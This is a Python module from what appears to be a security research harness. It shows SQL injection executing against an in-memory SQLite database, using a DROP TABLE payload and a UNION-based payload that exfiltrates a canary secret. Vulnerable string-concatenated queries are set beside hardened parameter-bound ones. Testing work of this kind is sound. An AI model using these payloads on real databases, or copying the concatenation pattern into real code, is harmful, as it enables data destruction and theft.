"""
N4 real-execution evidence: SQL side.

The earlier harness only checked that attacker bytes appeared in a *constructed*
SQL string. That is not proof of execution. This module executes the laundered
value against a real database and records actual state transitions, so the claim
is backed by what the engine did, not by what the string looked like.

Engine:          Python standard-library sqlite3 (SQLite 3.x), in-memory DB.
Execution APIs:  cursor.execute()        -- ONE statement per call (strict)
                 cursor.executescript()  -- runs a multi-statement script

Two host coding patterns are modelled, because the realised impact of the SAME
laundered value depends on which API the consuming application used:

  Pattern A (executescript sink): a host that builds a batch of audit statements
  and runs them with executescript(). The multi-statement payload
  `'); DROP TABLE audit;--` genuinely executes -- the table is dropped.

  Pattern B (execute sink): a host that runs a single lookup with execute().
  The multi-statement payload is REJECTED by the driver ("You can only execute
  one statement at a time"). That rejection is itself proof the value broke out
  of the string literal. A single-statement payload then exfiltrates data the
  tool was never scoped to read -- confirmed under the strict API.

Nothing here is mode-gated trickery: the only difference between vuln and
hardened is whether the structured field is concatenated (vuln) or bound as a
parameter / kept out of the SQL text (hardened).
"""
from __future__ import annotations

import sqlite3
from dataclasses import dataclass, field

from . import mode

MULTI_STATEMENT_PAYLOAD = "Robert'); DROP TABLE audit;--"
# Single-statement exfiltration: closes the string, UNIONs a secret table, comments out the tail.
UNION_EXFIL_PAYLOAD = "zzz' UNION SELECT secret FROM admin_secrets --"
CANARY_SECRET = "LABCANARY-7f3a-admin-token"


def _fresh_db() -> sqlite3.Connection:
    db = sqlite3.connect(":memory:")
    db.executescript(
        """
        CREATE TABLE audit(name TEXT, note TEXT);
        INSERT INTO audit VALUES ('seed', 'baseline row');
        CREATE TABLE admin_secrets(secret TEXT);
        INSERT INTO admin_secrets VALUES ('%s');
        """ % CANARY_SECRET
    )
    return db


def _tables(db: sqlite3.Connection) -> list[str]:
    return [r[0] for r in db.execute(
        "SELECT name FROM sqlite_master WHERE type='table' ORDER BY name"
    ).fetchall()]


@dataclass
class SqlEvidence:
    engine: str = f"sqlite3 / SQLite {sqlite3.sqlite_version}"
    api: str = ""
    sql_text: str = ""
    params: list = field(default_factory=list)
    tables_before: list = field(default_factory=list)
    tables_after: list = field(default_factory=list)
    drop_executed: bool = False
    driver_exception: str | None = None
    exfiltrated: list = field(default_factory=list)


def pattern_a_executescript(note: str) -> SqlEvidence:
    """Host appends the note to a batch audit script run via executescript()."""
    ev = SqlEvidence(api="cursor.executescript()")
    db = _fresh_db()
    ev.tables_before = _tables(db)
    if mode.is_vuln():
        # Note concatenated into a multi-statement script -> laundered value executes.
        ev.sql_text = f"INSERT INTO audit(name, note) VALUES ('acct-55231', '{note}');"
        try:
            db.executescript(ev.sql_text)
        except sqlite3.Error as e:
            ev.driver_exception = f"{type(e).__name__}: {e}"
    else:
        # Hardened: bound parameter, single statement, no script building.
        ev.sql_text = "INSERT INTO audit(name, note) VALUES (?, ?)"
        ev.params = ["acct-55231", note]
        db.execute(ev.sql_text, ev.params)
    ev.tables_after = _tables(db)
    ev.drop_executed = "audit" in ev.tables_before and "audit" not in ev.tables_after
    db.close()
    return ev


def pattern_b_execute(note: str) -> SqlEvidence:
    """Host runs a dedupe lookup via execute() (strict single-statement API)."""
    ev = SqlEvidence(api="cursor.execute()")
    db = _fresh_db()
    ev.tables_before = _tables(db)
    if mode.is_vuln():
        ev.sql_text = f"SELECT name FROM audit WHERE note = '{note}'"
        try:
            rows = db.execute(ev.sql_text).fetchall()
            ev.exfiltrated = [r[0] for r in rows]
        except sqlite3.Error as e:
            ev.driver_exception = f"{type(e).__name__}: {e}"
    else:
        ev.sql_text = "SELECT name FROM audit WHERE note = ?"
        ev.params = [note]
        rows = db.execute(ev.sql_text, ev.params).fetchall()
        ev.exfiltrated = [r[0] for r in rows]
    ev.tables_after = _tables(db)
    db.close()
    return ev


def run_sql_evidence() -> dict:
    """Produce the full SQL evidence set for the current mode."""
    return {
        "mode": mode.get_mode(),
        "A_multi_via_executescript": pattern_a_executescript(MULTI_STATEMENT_PAYLOAD),
        "B_multi_via_execute": pattern_b_execute(MULTI_STATEMENT_PAYLOAD),
        "B_union_via_execute": pattern_b_execute(UNION_EXFIL_PAYLOAD),
    }
